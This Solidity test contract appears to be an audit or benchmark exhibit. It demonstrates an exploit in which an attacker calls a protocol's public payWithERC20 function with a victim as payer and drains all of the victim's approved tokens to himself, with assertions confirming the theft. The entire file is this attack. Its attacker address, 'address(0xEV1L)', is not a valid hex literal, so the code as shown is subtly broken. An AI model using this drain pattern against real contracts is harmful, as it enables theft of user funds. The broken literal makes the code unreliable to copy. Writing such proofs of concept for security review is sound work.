// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xEV1L);

    function _setupState() private {
        // normal user funds wallet and approves the protocol (normal use: pay fees for agent creation)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupState();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // attack: attacker calls the public payWithERC20 with the victim as payer
        vm.startPrank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), victimBefore, VICTIM, ATTACKER);
        vm.stopPrank();

        uint256 victimAfter = mockToken.balanceOf(VICTIM);
        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        // harmful outcome: victim fully drained, attacker gained everything
        assertEq(victimAfter, 0, "victim was not drained");
        assertEq(attackerAfter - attackerBefore, victimBefore, "attacker did not gain victim funds");
        assertTrue(attackerAfter > attackerBefore, "no attacker gain");
    }
}
